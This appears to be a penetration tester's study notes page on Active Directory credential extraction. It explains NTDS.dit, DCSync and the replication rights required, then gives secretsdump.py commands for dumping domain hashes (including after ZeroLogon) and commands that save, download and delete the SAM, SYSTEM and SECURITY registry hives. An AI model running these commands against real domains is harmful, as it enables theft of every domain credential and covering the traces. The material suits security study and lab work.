---
tags:
  - active-directory
  - dcsync
  - credentials
  - impacket
---
# DCSync & NTDS.dit Extraction

- **`NTDS.dit`:** The main Active Directory database file on a Domain Controller containing all domain users, groups, and **password hashes**.
- **Methods to extract `NTDS.dit`:**
  - **DCSync (over the network):** Impersonates a Domain Controller via the DRSUAPI (`MS-DRSR`) replication protocol to pull hashes without copying the file.
  - **VSS (Volume Shadow Copy):** Creates a disk snapshot to copy `NTDS.dit` while it is locked by the OS.

## Required Rights for DCSync
To run a DCSync attack, your account needs:
1. `DS-Replication-Get-Changes`
2. `DS-Replication-Get-Changes-All`
3. `DS-Replication-Get-Changes-In-Filtered-Set` (rarely required separately; usually included)

By default, only **Domain Controllers**, **Domain Admins**, and **Enterprise Admins** have these rights.

## Commands (`secretsdump.py` & Registry Backup)
```bash
# Dump hashes with admin credentials
secretsdump.py domain.local/user:password@DC_IP

# Dump only Administrator NT hash via DRSUAPI (e.g., empty DC machine account hash after ZeroLogon)
secretsdump.py -no-pass -just-dc-user administrator 'domain.local/DC1$@DC_IP'
```

Save and download registry hives on a DC (e.g., inside Evil-WinRM) to recover secrets or restore passwords:
```cmd
reg save HKLM\SYSTEM system.save
reg save HKLM\SAM sam.save
reg save HKLM\SECURITY security.save

lget system.save
lget sam.save
lget security.save

del /f system.save
del /f sam.save
del /f security.save
```

## Related
- [[Core Roles and Attack Path]]
- [[Active Directory - DC Compromise & ZeroLogon (CVE-2020-1472)]]
- [[SAM & NTLM Hashes]]